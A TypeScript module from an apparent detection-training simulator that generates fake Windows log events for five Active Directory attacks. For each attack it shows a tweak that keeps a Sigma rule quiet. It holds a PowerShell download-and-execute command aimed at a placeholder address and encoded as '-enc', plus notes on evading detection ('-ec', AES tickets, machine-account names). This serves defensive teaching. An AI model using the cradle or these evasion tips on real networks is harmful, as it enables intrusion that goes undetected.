// The five attacks a visitor can launch, and for each one thing to change about it.
import { fieldsOf, withField } from './event';
import {
  ADDRESS, AES, RC4, REPLICATION_RIGHTS, SERVICES, USERS,
  connection, directoryAccess, failedLogon, logon, logonId, newProcess, processStart, scriptText, serviceTicket, sidOf,
  type Draft,
} from './network';
import type { Attack, AttackId, HostId, LogEvent, Suggestion } from './types';

interface Change {
  label: string;
  options: { name: string; note: string }[];
  /** Index of the option the attack itself uses. */
  start: number;
  apply: (events: LogEvent[], option: number) => LogEvent[];
}

interface Plan extends Omit<Attack, 'id' | 'events'> {
  /** `next` gives the time of the next event. */
  script: (next: () => number) => Draft[];
  change: Change;
}

const POWERSHELL = 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe';
const EXPLORER = 'C:\\Windows\\explorer.exe';
const DOWNLOAD = "IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.80/update.ps1')";

/** What PowerShell's encoded command flag really takes: base64 over UTF-16LE. */
const encodeCommand = (command: string) => btoa([...command].map((letter) => letter + '\0').join(''));

/** Sets one field on every event with this event ID. */
const setField = (events: LogEvent[], eventId: number, name: string, value: string) =>
  events.map((event) => (event.eventId === eventId ? withField(event, name, value) : event));

const asksFor = (account: string, right = '') => `${account} asks for ${right}`;

/**
 * The DCSync events as another account would cause them: its name, its SID and the machine it logs on from.
 * Only the logon has an IpAddress, and withField leaves the other events alone.
 */
const asAccount = (events: LogEvent[], account: string, from: HostId) => events.map((event) => {
  const isLogon = event.eventId === 4624;
  const role = isLogon ? 'Target' : 'Subject';
  const named = withField(withField(event, `${role}UserName`, account), `${role}UserSid`, sidOf(account));
  return {
    ...withField(named, 'IpAddress', ADDRESS[from]),
    says: isLogon ? `${account} logs on` : asksFor(account, event.tag),
    from,
  };
});

const SPRAY_LOUD = 'Five or more different accounts from one address in ten minutes is what the rule counts.';
const SPRAY_QUIET = 'With fewer than five accounts this rule stays quiet. Each wrong password still gets a low notice.';

const PLANS: Record<AttackId, Plan> = {
  spray: {
    name: 'Password spray',
    does: 'One common password, tried on many accounts',
    gap: 620,
    mainRule: 'SIGMA-COR-c0000001-0000-0000-0000-000000000002',
    script: (next) => USERS.map((user) => ({
      ...failedLogon(next(), 'DC01', 'LAPTOP', user),
      says: `Wrong password for ${user}`, tag: user, from: 'LAPTOP', to: 'DC01',
    })),
    change: {
      label: 'Accounts the attacker tries',
      options: [2, 3, 4, 5, 6, 7, 8].map((count) => ({ name: String(count), note: count < 5 ? SPRAY_QUIET : SPRAY_LOUD })),
      start: 6,
      apply: (events, option) => events.slice(0, option + 2),
    },
  },

  roast: {
    name: 'Kerberoasting',
    does: 'Gets passwords by cracking service tickets',
    gap: 560,
    mainRule: 'SIGMA-a0000001-0000-0000-0000-000000000015',
    script: (next) => SERVICES.map((service) => ({
      ...serviceTicket(next(), 'WS-02', 'b.cole', service, RC4),
      says: `b.cole wants a ticket for ${service}`, tag: service, from: 'WS-02', to: 'DC01',
    })),
    change: {
      label: 'Encryption the attacker asks for',
      options: [
        { name: 'RC4', note: 'RC4 is an old encryption that is easy to crack, so attack tools ask for it. Normal traffic here uses the newer AES.' },
        { name: 'AES-256', note: 'With AES each request looks like an ordinary one. Both rules look for RC4, so they stay quiet.' },
      ],
      start: 0,
      apply: (events, option) => setField(events, 4769, 'TicketEncryptionType', option ? AES : RC4),
    },
  },

  dcsync: {
    name: 'DCSync',
    does: 'Poses as a domain controller to copy passwords',
    gap: 900,
    mainRule: 'SIGMA-a0000001-0000-0000-0000-000000000055',
    script: (next) => {
      const session = logonId();
      return [
        {
          ...logon(next(), 'DC01', 'WS-03', 'k.stone', 'Kerberos', session),
          says: 'k.stone logs on', tag: 'Logon', from: 'WS-03', to: 'DC01',
        },
        ...REPLICATION_RIGHTS.map((right): Draft => ({
          ...directoryAccess(next(), 'k.stone', right.guid, session),
          says: asksFor('k.stone', right.name), tag: right.name, from: 'WS-03', to: 'DC01',
        })),
      ];
    },
    change: {
      label: 'Who asks for the copy',
      options: [
        { name: 'k.stone', note: "A person's account has no reason to ask a domain controller for a full copy." },
        {
          name: 'DC02$',
          note: 'Domain controllers copy from each other all day. A name ending in $ is a machine, so the rule ignores it.',
        },
      ],
      start: 0,
      apply: (events, option) => (option ? asAccount(events, 'DC02$', 'DC02') : asAccount(events, 'k.stone', 'WS-03')),
    },
  },

  pth: {
    name: 'Pass-the-hash',
    does: 'Logs on with a stolen hash, no password',
    gap: 1100,
    mainRule: 'SIGMA-a0000001-0000-0000-0000-000000000012',
    script: (next) => (['FS01', 'SQL01'] as const).map((server) => ({
      ...logon(next(), server, 'WS-02', 'm.frost', 'NTLM'),
      says: 'm.frost logs on with NTLM', tag: `Logon on ${server}`, from: 'WS-02', to: server,
    })),
    change: {
      label: 'Session key length in the logon',
      options: [
        {
          name: '0',
          note: "NTLM gives the same answer from a password as from its hash, so the server can't tell them apart. This rule looks for a key length of 0, a hint that many attack tools leave but no proof.",
        },
        {
          name: '128',
          note: 'This rule takes a 128-bit session key for a normal NTLM logon, so it stays quiet. A stolen hash can still be behind it.',
        },
      ],
      start: 0,
      apply: (events, option) => setField(events, 4624, 'KeyLength', option ? '128' : '0'),
    },
  },

  encoded: {
    name: 'Encoded PowerShell',
    does: 'Hides a download in a scrambled command',
    gap: 1000,
    mainRule: 'SIGMA-b0000001-0000-0000-0000-000000000004',
    script: (next) => {
      const powershell = newProcess();
      const program = {
        image: POWERSHELL,
        commandLine: `powershell.exe -NoProfile -enc ${encodeCommand(DOWNLOAD)}`,
        parent: EXPLORER,
      };
      return [
        {
          ...processStart(next(), 'WS-01', 'e.novak', program, powershell),
          says: 'PowerShell starts with a scrambled command', tag: 'Process start', to: 'WS-01',
        },
        {
          ...scriptText(next(), 'WS-01', DOWNLOAD),
          says: 'The command, unscrambled by Windows', tag: 'Script text', to: 'WS-01',
        },
        {
          ...connection(next(), 'WS-01', 'e.novak', POWERSHELL, { ip: '192.0.2.80', port: '80' }, powershell),
          says: 'PowerShell connects to 192.0.2.80', tag: 'Connection', from: 'WS-01', to: 'NET',
        },
      ];
    },
    change: {
      label: 'How the flag is spelled',
      options: [
        { name: '-enc', note: 'The rule looks for -enc, -EncodedCommand or FromBase64String in the command line.' },
        {
          name: '-ec',
          note: 'PowerShell accepts -ec too, and this rule does not list it. The other two events still give the attack away.',
        },
      ],
      start: 0,
      apply: (events, option) => events.map((event) => {
        const command = fieldsOf(event).find(([name]) => name === 'CommandLine')?.[1];
        if (event.eventId !== 1 || command === undefined) return event;
        return withField(event, 'CommandLine', command.replace(/ -(enc|ec) /, option ? ' -ec ' : ' -enc '));
      }),
    },
  },
};

export const ATTACK_IDS = Object.keys(PLANS) as AttackId[];

function planOf(id: AttackId): Plan {
  if (!Object.hasOwn(PLANS, id)) throw new Error(`There is no attack called ${id}`);
  return PLANS[id];
}

export function stageAttack(id: AttackId, startTime: number): Omit<Attack, 'events'> & { drafts: Draft[] } {
  const { name, does, gap, mainRule, script } = planOf(id);
  let count = 0;
  const drafts = script(() => startTime + gap * count++);
  return { id, name, does, gap, mainRule, drafts };
}

export function suggest(id: AttackId, events: LogEvent[]): Suggestion {
  const { label, start, options, apply } = planOf(id).change;
  return { label, start, options: options.map((option, index) => ({ ...option, events: apply(events, index) })) };
}
